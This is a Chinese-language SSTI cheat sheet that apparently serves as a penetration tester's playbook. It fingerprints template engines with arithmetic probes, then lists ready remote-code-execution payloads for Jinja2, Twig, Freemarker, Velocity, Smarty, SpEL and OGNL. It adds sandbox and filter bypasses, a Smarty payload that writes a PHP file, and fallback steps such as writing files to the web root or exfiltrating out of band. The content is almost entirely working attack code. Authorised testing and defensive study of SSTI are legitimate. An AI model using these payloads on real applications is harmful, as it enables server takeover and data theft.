# 模板注入（SSTI）

## 引擎指纹

先发算术探针，看哪一组被求值：

| 引擎 | 探针 | 期望 |
| --- | --- | --- |
| Jinja2 / Twig | `{{7*7}}` | `49` |
| Twig（旧） | `{{7*'7'}}` | `49`（Jinja2 为 `7777777`） |
| Freemarker | `${7*7}` | `49` |
| Velocity | `#set($x=7*7)$x` | `49` |
| Smarty | `{7*7}` / `{math equation="7*7"}` | `49` |
| Thymeleaf | `${7*7}` / `*{7*7}` | `49` |
| ERB / EJS | `<%= 7*7 %>` | `49` |
| Pug | `#{7*7}` | `49` |
| Handlebars | `{{#with "s" as |x|}}{{x}}{{/with}}` | 结构差异 |
| Mako | `${7*7}` | `49` |
| Spring SpEL | `#{7*7}` / `${7*7}` | `49` |
| OGNL（Struts） | `%{7*7}` | `49` |

## 按引擎取执行

### Jinja2

```text
{{config}}
{{self.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[1].__subclasses__()[<idx>]('id',shell=True,stdout=-1).communicate()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
```

过滤器与拼接绕过：`|attr('__class__')`、`request['__class__']`、`{%print(...)%}`、`{{'%c'|format(97)}}`、`{{().__class__.__bases__[0].__subclasses__()}}`。

### Twig

```text
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
{{['id',0]|sort('system')}}
```

### Freemarker

```text
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
```

### Velocity

```text
#set($e="e")$e.getClass().forName("java.lang.Runtime").getRuntime().exec("id")
```

### Smarty

```text
{system('id')}
{php}system('id');{/php}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php ...?>",self::clearConfig())}
```

### SpEL / OGNL

```text
#{T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.Runtime).getRuntime().exec('id')}
%{(#cmd='id').(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec(#cmd))}
```

## 判定

- `hit`：算术探针被求值 **且** 执行探针返回命令输出/回连
- 只求值算术、执行被沙箱拦：`unverified`，记录沙箱类型
- 假点：模板把 `{{7*7}}` 原样输出（未渲染），或被前端 JS 解析

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 算术不求值 | 换引擎探针组；确认输入是否进了模板 |
| 执行被沙箱拦 | 找过滤器/函数绕过；换 `attr`/反射链 |
| 无回显 | 写文件到 Web 路径，或 OAST 外带 |
| 只影响邮件/PDF 渲染 | 从渲染产物取结果 |
